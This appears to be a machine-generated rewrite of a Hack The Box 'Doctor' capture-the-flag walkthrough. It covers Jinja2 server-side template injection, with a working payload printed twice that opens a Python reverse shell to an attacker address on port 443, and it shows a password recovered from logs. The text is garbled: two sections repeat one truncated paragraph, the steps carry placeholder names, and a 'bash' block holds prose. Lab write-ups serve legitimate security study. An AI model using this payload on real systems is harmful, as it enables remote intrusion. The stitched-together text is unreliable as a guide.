# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1521C4489A538A78`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Doctor/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Doctor/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon enumerate the ports 22/tcp ssh 80/tcp http 8089/tcp ssl/http Splunkd httpd In this place ,there is a tricky thing, when we change the hosts file and add the doctors.htb The index page would redirect to /login?next=%2F I guess it would because of port 8089 is the main domain page. \ Let's register an account and we can update the account information When we want to exchange to the admin ,we can find user admin is existed. When we successfully post the first post, we can find something interesting from the source code Archive--> Let's check this url. As web, I can see one other user on the box, shaun: user.txt is in shaun’s home directory, but I can’t read it yet. web is also a member of the adm group: uid=1001(web) gid=1001(web) groups=1001(web),4(adm) This is interesting because it means that web can read log files. I did a quick grep through all the logs for the string passw (w

## Concept

1, Recon enumerate the ports 22/tcp ssh 80/tcp http 8089/tcp ssl/http Splunkd httpd In this place ,there is a tricky thing, when we change the hosts file and add the doctors.htb The index page would redirect to /login?next=%2F I guess it would because of port 8089 is the main domain page. \ Let's register an account and we can update the account information When we want to exchange to the admin ,we can find user admin is existed. When we successfully post the first post, we can find something interesting from the source code Archive--> Let's check this url. As web, I can see one other user on the box, shaun: user.txt is in shaun’s home directory, but I can’t read it yet. web is also a member of the adm group: uid=1001(web) gid=1001(web) groups=1001(web),4(adm) This is interesting because it means that web can read log files. I did a quick grep through all the logs for the string passw (w

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

	
	
 	Archive
 	hello

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
Python web servers can be vulnerable to Server Side Template Injections. If the user input isn’t sanitized, it can be included in template code rather than handled as text, and this can allow for remote code execution. OWASP has a page that goes into good detail on the background. A quick example would be a Python Jinja2-based server that has a route like this:

@app.route("/hello")
def hello():
    user = request.values.get("user")
    return Jinja2.from_string(f'Hello {user}!').render()

If the user submits a get request like /hello?user={{7*7}}, the result would be Hello 49!, because the render function would process the text inside curly brackets.
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:

	
	
 	Archive
 	hello

			
			49

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** {% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("python3 -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect((\"{target_ip}\",443)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); p=subprocess.call([\"/bin/bash\", \"-i\"]);'").read().zfill(417)}}{%endif%}{% endfor %}

{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{target_ip}\",443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/bash\", \"-i\"]);'").read().zfill(417)}}{%endif%}{% endfor %}

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
"POST /reset_password?email=Guitar123" 500 453 "http://doctor.htb/reset_password"

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** sudo -l
[sudo] password for shaun: Guitar123

Sorry, user shaun may not run sudo on doctor.

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Doctor/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Doctor/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
